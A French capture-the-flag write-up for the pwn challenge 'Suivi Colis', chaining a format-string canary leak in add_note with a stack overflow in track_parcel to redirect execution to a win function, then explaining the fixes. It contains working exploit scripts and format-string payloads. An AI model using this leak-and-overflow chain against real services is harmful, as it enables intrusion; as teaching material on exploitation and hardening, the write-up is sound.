---
title: "IPNET CYBER BATTLE 2026 : Suivi Colis (Pwn)"
description: "Une fuite par format string contourne un stack canary, puis un buffer overflow redirige l'execution vers une fonction win. Un writeup ret2win complet."
date: 2026-08-24 11:00:00 +0000
categories: [Writeups, IPNET CYBER BATTLE 2026]
hidden: true
tags: [ctf, ipnet-cyber-battle, pwn, buffer-overflow, format-string, canary, ret2win]
image:
  path: /assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-11.png
  alt: Désassemblage de la fonction track_parcel
---

C'est le challenge d'exploitation binaire de l'événement. Il combine deux bugs distincts dans un même programme : une faille de format string et un buffer overflow. Pris séparément, chacun est partiellement contenu ; enchaînés dans le bon ordre, ils ouvrent un chemin complet vers le flag.

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | IPNET CYBER BATTLE 2026 |
| **Catégorie** | Pwn |
| **Flag** | `IPNET{frmt_str1ng_c0l1l0m3_tr4ck}` |
| **Connexion** | `nc challenge.ipnetcyberbattle.net 4001` |
| **Auteur du challenge** | p0w3r0ff |
| **Résolu par** | **5KY11D01** |

---

## Énoncé du challenge

> **ColiLomé** exploite un terminal de suivi pour ses agents du centre de tri : consultation d'un numéro de colis, statut de tournée, prise de notes. Le service écoute sur le réseau interne d'exploitation.
>
> On te demande de vérifier s'il fuit des données sensibles.
>
> `nc challenge.ipnetcyberbattle.net 4001`
>
> Format du flag : `IPNET{...}`. Un fichier `suivis_colis.zip` est joint.

---

## Étape 1 : reconnaissance du binaire

On dézippe d'abord le fichier joint avec `unzip` :

```bash
unzip suivis_colis.zip
```

![Extraction de l'archive](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-01.png){: .shadow .rounded-10 }

On a maintenant deux fichiers : `COLIS.md` et `suivi`. On lit d'abord `COLIS.md`, puis on identifie le type de `suivi`.

```bash
cat COLIS.md
```

![Le contenu de COLIS.md](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-02.png){: .shadow .rounded-10 }

Il décrit le format des numéros de colis : un préfixe `TG-228-`, 7 chiffres, et un contrôle de cohérence de type Luhn sur les chiffres (exemple : `TG-228-1840291`). Pour l'instant, c'est juste une information qu'on note pour plus tard.

Ensuite, on utilise `file` pour identifier le type de `suivi` :

```bash
file suivi
```

![La commande file sur suivi](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-03.png){: .shadow .rounded-10 }

Décortiquons chaque segment :

- **`ELF 64-bit LSB executable`** : un exécutable au format ELF (le format standard des binaires Linux, l'équivalent d'un `.exe` Windows), en 64 bits. **LSB** veut dire least significant byte first, c'est-à-dire little-endian.
- **`x86-64`** : l'architecture du processeur ciblée. Les registres font 64 bits, et une adresse mémoire fait 8 octets.
- **`dynamically linked`** : le binaire ne contient pas toutes ses fonctions lui-même ; il fait appel à des librairies partagées chargées au démarrage, comme `libc` (qui fournit `printf`, `fgets`, `fopen`). C'est pour ça qu'on voit `interpreter /lib64/ld-linux-x86-64.so.2` juste après.
- **`not stripped`** : les symboles (noms de fonctions et de variables) sont toujours présents. On va pouvoir les lister directement plutôt que de deviner à quoi correspond chaque bloc de code.

La question suivante : est-ce que le programme a des protections de sécurité activées (position aléatoire en mémoire, pile non exécutable, protection contre les débordements de pile) ? Ça demande de creuser plus profondément dans la structure du fichier.

## Étape 2 : vérifier les protections de sécurité du binaire

Avant de chercher les bugs, on doit savoir **quelles protections sont actives**, parce que ça détermine toute la stratégie d'exploitation. On utilise la bibliothèque Python `pyelftools`, qui analyse et extrait des informations des fichiers ELF.

On crée un fichier `analyse.py` :

```python
from elftools.elf.elffile import ELFFile

with open("suivi", "rb") as f:
    elf = ELFFile(f)
    print("Type:", elf.header['e_type'])          # ET_EXEC = pas de PIE (adresses fixes)

    for seg in elf.iter_segments():
        if seg['p_type'] == 'PT_GNU_STACK':
            print("Stack executable:", bool(seg['p_flags'] & 0x1))   # NX ?
        if seg['p_type'] == 'PT_GNU_RELRO':
            print("RELRO (partiel au moins)")

    symtab = elf.get_section_by_name('.symtab')
    for sym in symtab.iter_symbols():
        if 'stack_chk' in sym.name:
            print("Canary present:", sym.name)
        if sym['st_info']['type'] == 'STT_FUNC' and sym['st_value']:
            print(hex(sym['st_value']), sym['st_size'], sym.name)
```

Ce qu'on cherche à observer : le type du binaire (PIE ou pas, qui détermine si les adresses sont fixes ou aléatoires), si la stack est exécutable, si un canary est présent, et la liste complète des fonctions.

```bash
python analyse.py
```

![La sortie de analyse.py](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-04.png){: .shadow .rounded-10 }

### Les protections du binaire

```text
Type: ET_EXEC
Stack executable: False
RELRO (partiel au moins)
Canary present: __stack_chk_fail@GLIBC_2.4
```

- **`ET_EXEC`** : pas de PIE, adresses fixes à chaque exécution.
- **Stack exécutable : False** : NX est actif, pas de shellcode sur la pile.
- **RELRO partiel** : certaines protections sur la table des fonctions dynamiques (GOT), pas critique pour notre approche.
- **Canary présent** : il va falloir en tenir compte. Un overflow qui touche l'adresse de retour va le croiser en chemin.

Un **canary** est une protection automatique contre les buffer overflows, insérée par le compilateur. Ça oriente déjà vers un buffer overflow.

### La liste des fonctions (triée par adresse)

Après avoir retiré les fonctions générées par le compilateur (qui ne sont pas dans le code source du développeur), celles qui appartiennent au challenge sont :

```text
0x4011f6  194  win
0x4012b8  311  luhn_ok
0x4013ef  259  track_parcel
0x4014f2  198  add_note
0x4015b8  141  menu
0x401645  224  main
```

Six fonctions du développeur. On a déjà des intuitions sur leur rôle, grâce à `COLIS.md` et aux noms :

- `menu` : probablement l'affichage des options au lancement.
- `main` : la boucle principale, qui appelle les autres selon le choix de l'utilisateur.
- `luhn_ok` : la validation du numéro de colis (l'algorithme Luhn de `COLIS.md`).
- `track_parcel` : suivi d'un colis (lit sûrement un numéro entré par l'utilisateur).
- `add_note` : ajout d'une note (lit sûrement un texte entré par l'utilisateur).
- `win` : un nom qui saute aux yeux. Dans un challenge PWN, une fonction nommée littéralement "win" sans lien évident avec la logique de suivi de colis est presque toujours **la cible finale à atteindre**, pas une fonction censée être appelée normalement.

## Étape 3 : désassembler les fonctions intéressantes

Pour confirmer ce que fait chaque fonction (plutôt que de deviner sur la base du nom), on désassemble avec la bibliothèque Python `capstone`, qui convertit du code machine en assembleur lisible. On commence par `win`, puisque c'est notre objectif final.

On crée `disas.py` :

```python
from elftools.elf.elffile import ELFFile
from capstone import Cs, CS_ARCH_X86, CS_MODE_64

def disas(name, addr, size):
    with open("suivi", "rb") as f:
        elf = ELFFile(f)
        text = elf.get_section_by_name('.text')
        off = addr - text['sh_addr']
        code = text.data()[off:off+size]
    md = Cs(CS_ARCH_X86, CS_MODE_64)
    print(f"=== {name} ===")
    for insn in md.disasm(code, addr):
        print(f"{insn.address:#x}: {insn.mnemonic} {insn.op_str}")

disas("win", 0x4011f6, 194)
```

![Le désassemblage de win](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-05.png){: .shadow .rounded-10 }

En regardant les instructions `call`, ce sont des appels vers des fonctions de la librairie C standard via la PLT. Les adresses seules ne nous disent pas quelle fonction libc est appelée, il faut donc les résoudre. On utilise `objdump` :

```bash
objdump -d suivi > full_disas.txt
grep -E "^0000000000401100|^0000000000401030|^00000000004010c0|^0000000000401080|^00000000004010e0|^0000000000401040|^0000000000401060" full_disas.txt
```

![Résolution des adresses PLT de win](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-06.png){: .shadow .rounded-10 }

On voit maintenant que `win` fait `fopen -> fgets -> fputs -> fflush -> fclose`, exactement la séquence classique en C pour "ouvrir un fichier, lire son contenu, l'afficher à l'écran, puis le fermer proprement".

On sait que `win` ouvre un fichier et l'affiche, mais pas **quel fichier**. Le nom du fichier est une chaîne stockée ailleurs dans le binaire, référencée par une adresse relative `rip + offset` juste avant chaque `call`. On demande à `objdump` de résoudre les adresses autour de `win` :

```bash
objdump -d suivi | grep -A30 "<win>:"
```

![objdump autour de win](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-07.png){: .shadow .rounded-10 }

```text
401210: lea 0xdf1(%rip),%rax   # 402008 <_IO_stdin_used+0x8>
40121a: lea 0xde9(%rip),%rax   # 40200a <_IO_stdin_used+0xa>
401224: call fopen@plt
```

Les deux arguments de `fopen` pointent vers `0x402008` et `0x40200a`, des adresses dans `.rodata` (constantes en lecture seule), là où sont stockées les chaînes littérales du programme. On lit les octets bruts à ces adresses :

```bash
objdump -s -j .rodata suivi
```

![Le dump de .rodata](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-08.png){: .shadow .rounded-10 }

```text
402000: 01000200 00000000 72002f66 6c61672e   ........r./flag.
402010: 74787400 666c6167 20696e64 6973706f   txt.flag indispo
```

En décodant octet par octet, en repérant les séparateurs `\0` (`00` en hexa = fin de chaîne C) :

- À `0x402008` : `"r"` puis un `00` (`72 00` = `r\0`), le mode d'ouverture de `fopen`, `"r"` = lecture seule. C'est le deuxième argument.
- À `0x40200a` : `"/flag.txt"` (`2f 66 6c 61 67 2e 74 78 74 00`), le nom du fichier, premier argument.

**Donc l'appel réel est `fopen("/flag.txt", "r")`.** `win` ouvre `/flag.txt` à la racine du système de fichiers, le lit avec `fgets` et l'affiche avec `fputs`.

Plus loin dans le dump, on aperçoit d'autres chaînes qui confirment notre compréhension du programme, dont un `IPNET{p4s_d4ns_l3_b1n}`, un flag en dur dans le binaire. Il est assez parlant : "p4s d4ns l3 b1n" se lit "pas dans le binaire", donc c'est un faux flag (je l'ai essayé quand même, juste au cas où).

Notre objectif final est confirmé : **faire sauter le programme vers `win()` au lieu de continuer son exécution normale.** Ensuite, il faut trouver une fonction qui lit une entrée utilisateur et nous laisse écraser l'adresse de retour sur la pile.

## Étape 4 : le format string dans add_note

La fonction la plus susceptible de gérer une entrée utilisateur est `add_note`. On la désassemble en changeant la dernière ligne de `disas.py` par `disas("add_note", 0x4014f2, 198)`.

![Le désassemblage de add_note](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-09.png){: .shadow .rounded-10 }

Il y a deux nouvelles adresses PLT qu'on n'avait pas vues (`0x401090`, `0x401070`). On les résout :

```bash
grep -E "401070|401090" full_disas.txt
```

![Résolution des nouvelles adresses PLT](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-10.png){: .shadow .rounded-10 }

```text
0x401070 -> printf     (nouveau, et crucial)
0x401090 -> memset     (nouveau)
```

En relisant `add_note` avec la table complète, il y a **trois appels à `printf`**. Le troisième (`0x40158b`) arrive juste après le `fgets` qui lit l'entrée utilisateur, ce qui le rend le plus suspect :

```text
0x401583: lea rax, [rbp - 0x110]   ; adresse du buffer utilisateur -> rax
0x401586: mov eax, 0
0x40158b: call printf
```

Il n'y a **aucun `mov rdi, rax`** qui poserait un format `"%s"`. Le buffer contenant l'entrée utilisateur devient le **premier argument de `printf`**, sans format `"%s"` explicite. C'est exactement la signature d'une faille de **format string** : `printf(buffer)` au lieu de `printf("%s", buffer)`.

La conséquence exploitable : si on envoie une saisie contenant des spécificateurs de format (`%p`, `%x`, `%lx`), `printf` les interprète et **lit des données depuis la pile**, ce qui peut révéler des adresses mémoire, des valeurs locales, et le **stack canary** qu'on cherche à contourner.

## Étape 5 : le buffer overflow dans track_parcel

Ensuite, on désassemble `track_parcel` pour confirmer qu'il contient un overflow classique, avec `disas('track_parcel', 0x4013ef, 259)`.

![Le désassemblage de track_parcel](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-11.png){: .shadow .rounded-10 }

Analyse du flux :

1. Le prologue (`sub rsp, 0x50`) réserve 80 octets pour les variables locales.
2. Le canary est mis en place (`mov rax, qword ptr fs:[0x28]`, stocké à `rbp - 8`).
3. La lecture utilisateur :

```text
lea rax, [rbp - 0x50]   ; adresse du buffer, tout en bas de l'espace réservé
mov esi, 0x100          ; 256 octets autorisés
mov rdi, rax
call 0x4010c0           ; probablement fgets(buf, 256, stdin)
```

Le buffer ne dispose que de **72 octets utiles** (80 réservés moins 8 pour le canary), mais la lecture accepte jusqu'à **256 octets**. Cet écart est la faille.

`track_parcel` contient un **buffer overflow** classique et exploitable : il lit jusqu'à 256 octets dans un espace qui n'en tolère que 72 avant d'atteindre des données sensibles de la pile (canary, puis saved RBP, puis adresse de retour).

Mais on ne peut pas encore l'exploiter directement, parce qu'il y a un canary entre le buffer et l'adresse de retour. Si on envoie plus de 72 octets sans la valeur exacte du canary, le programme détecte la corruption et plante avant d'utiliser notre adresse de retour piégée.

## Étape 6 : calculer l'offset de l'overflow

On formalise la structure de la pile à partir de ce qu'on a confirmé dans `track_parcel` :

```text
sub rsp, 0x50              ; réserve 80 octets (0x50)
lea rax, [rbp - 0x50]      ; le buffer commence à rbp - 0x50
mov qword ptr [rbp - 8], rax   ; le canary est stocké à rbp - 8
```

Distance buffer vers canary : `0x50 - 0x8 = 0x48 = 72 octets`.

| Segment | Taille | Position |
|:---|:---|:---|
| Buffer utilisateur | 72 octets | `rbp - 0x50` à `rbp - 0x08` |
| Canary | 8 octets | `rbp - 0x08` à `rbp` |
| Saved RBP | 8 octets | `rbp` à `rbp + 0x08` |
| Adresse de retour | 8 octets | `rbp + 0x08` à `rbp + 0x10` |

Le payload complet :

```text
72 (bourrage buffer) + 8 (canary exact) + 8 (bourrage saved RBP) + 8 (adresse de win) = 96 octets
```

Le point critique : sur ces 96 octets, on ne peut pas mettre n'importe quoi partout. Les 72 premiers octets et les 8 octets de bourrage RBP peuvent être arbitraires (par exemple des `A` et des `B`). Mais les 8 octets du canary doivent être *exactement* la vraie valeur du canary de cette session, sinon le programme détecte la corruption et s'arrête, et les 8 derniers octets doivent être l'adresse de `win` correctement encodée en little-endian.

## Étape 7 : se connecter au service et fuiter le canary

D'abord, on voit à quoi ressemble le programme en direct sur le serveur distant :

```bash
nc challenge.ipnetcyberbattle.net 4001
```

![Le menu en direct via netcat](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-12.png){: .shadow .rounded-10 }

Le menu confirme le mapping qu'on supposait :

- **Option 1** -> `track_parcel` (notre cible pour l'overflow)
- **Option 2** -> `add_note` (notre cible pour la fuite de canary)

En testant l'option 2 avec un texte normal, il le renvoie tel quel derrière "Enregistre: ", exactement ce que fait un `printf(buffer)` avec un texte sans caractères spéciaux. La différence n'apparaît qu'avec des `%p`, `%x`. On se reconnecte, on choisit l'option 2, et on envoie un payload de format string :

```text
%1$p %2$p %3$p %4$p %5$p %6$p %7$p %8$p %9$p %10$p
```

![La fuite par format string](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-13.png){: .shadow .rounded-10 }

```text
Enregistre: 0x7ffcebab7c30 (nil) (nil) 0x1 (nil) 0x2432252070243125 ...
```

La faille de format string fonctionne. La position 1 ressemble à une adresse de pile (`0x7ffc...`). Les positions 6 et suivantes sont notre propre chaîne d'entrée relue (`0x25` = `%`, `0x31` = `1`, `0x24` = `$`, `0x70` = `p`). On a la preuve que ça marche, mais on n'a pas scanné assez loin pour trouver le canary. Il faut un scan plus large avec un script. On demande un helper `scan_canary.py` :

```python
import socket

def recv_all(s, timeout=1.5):
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

s = socket.create_connection(("challenge.ipnetcyberbattle.net", 4001), timeout=10)
print(recv_all(s).decode(errors="replace"))

s.sendall(b"2\n")
recv_all(s)

# scan resserre : positions 30 a 50 seulement, payload plus court
payload = " ".join(f"{i}:%{i}$p" for i in range(30, 51)) + "\n"
print("Longueur du payload:", len(payload))
s.sendall(payload.encode())

out = recv_all(s, timeout=2).decode(errors="replace")
print(out)

s.close()
```

![La sortie de scan_canary.py](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-14.png){: .shadow .rounded-10 }

Analyse position par position :

```text
30-37 : (nil)
38 : 0x7fff39d0ac70    <- adresse de pile
39 : 0x81345cdbf1056900 <- candidat canary (se termine par 00)
40 : 0x7fff39d0ac70    <- meme adresse de pile qu'en position 38
41 : 0x4016eb          <- ressemble a une adresse de code
43 : 0x402145          <- autre adresse de code plausible
45 : 0x81345cdbf1056900 <- MEME valeur qu'en position 39
49 : 0x401645          <- adresse de code
```

Trois observations se confirment mutuellement :

1. **Position 39 = position 45** : la même valeur `0x81345cdbf1056900` apparaît deux fois, et elle se termine par `00`, exactement la signature du canary (sous Linux x86-64, l'octet de poids faible du canary est nul).
2. **Position 41 = `0x4016eb`** : `main` commence à `0x401645` et fait 224 octets, donc elle se termine autour de `0x401725`. `0x4016eb` tombe pile dans cette plage, c'est donc très probablement l'adresse de retour vers `main`.
3. **Position 49 = `0x401645`** : exactement le début de `main` d'après `analyse.py`, ce qui valide que notre mapping de positions est fiable.

**Le canary de cette session est `0x81345cdbf1056900`, à la position 39.**

Une précaution importante : cette valeur est spécifique à cette connexion. Si on se reconnecte, le canary sera différent (il est généré une fois par lancement de processus). Donc pour l'exploit final, il faut faire la fuite et l'overflow dans la **même session TCP**, sans se déconnecter entre les deux.

## Étape 8 : construire l'exploit final

On écrit un script (`final_exploit.py`) qui, dans **une seule connexion TCP** :

1. Se connecte et lit le menu.
2. Choisit l'option 2 (`add_note`) et envoie `%39$016lx` pour fuiter le canary en hexadécimal propre.
3. Reconvertit ce canary en octets bruts (little-endian).
4. Choisit l'option 1 (`track_parcel`) et envoie le payload d'overflow : 72 octets de bourrage + canary + 8 octets de bourrage (saved RBP) + adresse de `win`.

```python
import socket
import struct
import re

def recv_all(s, timeout=1.5):
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

def solve():
    s = socket.create_connection(("challenge.ipnetcyberbattle.net", 4001), timeout=10)

    # lire le menu
    recv_all(s)

    # 1) fuite du canary via add_note (option 2)
    s.sendall(b"2\n")
    recv_all(s)
    s.sendall(b"%39$016lx\n")
    out = recv_all(s, timeout=2).decode(errors="replace")
    print("Reponse brute:", out)

    match = re.search(r"Enregistre:\s*([0-9a-f]{16})", out)
    if not match:
        print("Canary non trouve, arret.")
        return

    canary = int(match.group(1), 16)
    print("Canary (valeur):", hex(canary))

    canary_bytes = struct.pack("<Q", canary)
    print("Canary (octets):", canary_bytes)

    if 0x0a in canary_bytes:
        print("ATTENTION: le canary contient un octet newline, reconnecte-toi et reessaie.")
        return

    # 2) overflow + ret2win (option 1)
    WIN = 0x4011f6
    payload = b"A" * 72 + canary_bytes + b"B" * 8 + struct.pack("<Q", WIN) + b"\n"

    s.sendall(b"1\n")
    recv_all(s)
    s.sendall(payload)

    result = recv_all(s, timeout=3).decode(errors="replace")
    print("=== Resultat final ===")
    print(result)

    s.close()

solve()
```

![Le résultat de l'exploit final](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-15.png){: .shadow .rounded-10 }

C'était dur, mais le flag est en poche :

```text
=== Resultat final ===
Numero invalide.
IPNET{frmt_str1ng_c0l1l0m3_tr4ck}
```

Récapitulons ce qui vient de se passer :

1. **Le canary fuité** se termine par `00`, exactement la signature attendue. Confirmé.
2. **Le payload envoyé à `track_parcel`** : 72 `A` + 8 octets exacts du canary (repackés en little-endian) + 8 `B` (saved RBP, sans importance) + adresse de win (`0x4011f6`, little-endian). Comme le canary correspondait à celui généré pour cette session, la vérification `__stack_chk_fail` à la fin de `track_parcel` est passée sans broncher.
3. **"Numero invalide."** n'est pas une erreur : c'est la preuve que l'exécution a suivi le chemin prévu. Ce message vient du code normal de `track_parcel` (la validation `luhn_ok` qui rejette `"AAAA..."`), mais au lieu de faire un `ret` normal vers `main`, l'adresse de retour qu'on avait écrasée a redirigé l'exécution vers `win()`, qui a ouvert `/flag.txt`, l'a lu, et l'a affiché.

```text
IPNET{frmt_str1ng_c0l1l0m3_tr4ck}
```

## En somme : une chaîne de défenses insuffisantes

```text
Couche 1 : binaire non strippe, symboles visibles
    (des noms comme "win" orientent directement l'attaquant vers l'objectif)
Couche 2 : stack canary present
    (protection active contre l'ecrasement direct de l'adresse de retour)
Couche 3 : add_note() fait printf(buffer) au lieu de printf("%s", buffer)
    (la vraie vulnerabilite technique : une faille de format string qui lit la pile a volonte)
Couche 4 : track_parcel() fait fgets(buf, 0x100, stdin) dans un buffer de 72 octets
    (un buffer overflow classique, mais insuffisant seul a cause du canary)
Resultat : le format string neutralise la protection de l'overflow -> ret2win vers win() -> lecture de /flag.txt
```

Chaque couche, prise individuellement, est une mauvaise pratique classique et bien réelle qu'on retrouve dans du vrai code C, pas seulement dans des CTF :

- **`printf(buffer)` au lieu de `printf("%s", buffer)`** est une erreur extrêmement courante quand un développeur veut juste "afficher ce que l'utilisateur a tapé". C'est une vraie classe de vulnérabilité (CWE-134) derrière de vrais CVE historiques (par exemple dans wu-ftpd, et plus récemment dans des firmwares embarqués).
- **Le stack canary**, activé par défaut sur la plupart des compilations modernes (`gcc` avec `fstack-protector`), est une bonne pratique de durcissement ; mais il protège contre un seul scénario précis (écraser l'adresse de retour en aveugle). Il ne protège pas contre une fuite d'information qui révèle sa valeur exacte au préalable.
- **Un binaire non strippé** facilite énormément la reconnaissance, mais ce n'est pas la cause racine : même strippé, le même enchaînement (fuite plus overflow) reste possible, juste plus long à mettre en place.

### Le point le plus important

La protection canary repose entièrement sur l'hypothèse que **sa valeur reste secrète pour l'attaquant**. Dès que cette hypothèse tombe (le format string dans `add_note`), le canary cesse d'être un mur infranchissable et devient une simple donnée à recopier correctement dans le payload. C'est le danger d'avoir **deux bugs distincts dans le même programme** : pris séparément, chacun est partiellement contenu (le format string ne fait que lire de la mémoire, l'overflow est bloqué par le canary), mais combinés dans le bon ordre, ils s'annulent mutuellement et ouvrent un chemin d'exploitation complet.

### Comment la prévenir

S'il ne fallait corriger qu'un bug en priorité absolue, ce serait le **format string dans `add_note`** : c'est lui qui transforme une protection efficace (le canary) en un obstacle contournable, en permettant de lire n'importe quelle donnée de la pile à volonté.

La faille critique est l'appel `printf(buffer)` dans `add_note`, qui traite une saisie utilisateur comme une chaîne de format au lieu d'une simple donnée à afficher. Il faut systématiquement écrire `printf("%s", buffer)` (ou `puts(buffer)` si aucun formatage n'est nécessaire), et plus largement activer les avertissements du compilateur qui détectent ce pattern automatiquement (`-Wformat -Wformat-security` sous `gcc`, voire `-Werror` pour bloquer la compilation). En parallèle, corriger le buffer overflow dans `track_parcel` en alignant la taille lue par `fgets` sur la taille réelle du buffer (`fgets(buf, sizeof(buf), stdin)` plutôt qu'une constante codée en dur comme `0x100`), l'erreur la plus fréquente à l'origine des overflows en C. Enfin, il est recommandé de compiler les binaires de production avec le symbole strippé (`strip` ou `-s` au link) pour ne pas faciliter la reconnaissance, et d'activer le PIE en plus du canary et de NX, pour qu'un overflow ne puisse même pas viser une adresse fixe comme celle de `win()` sans une fuite d'adresse supplémentaire.

Challenge résolu par **5KY11D01**.
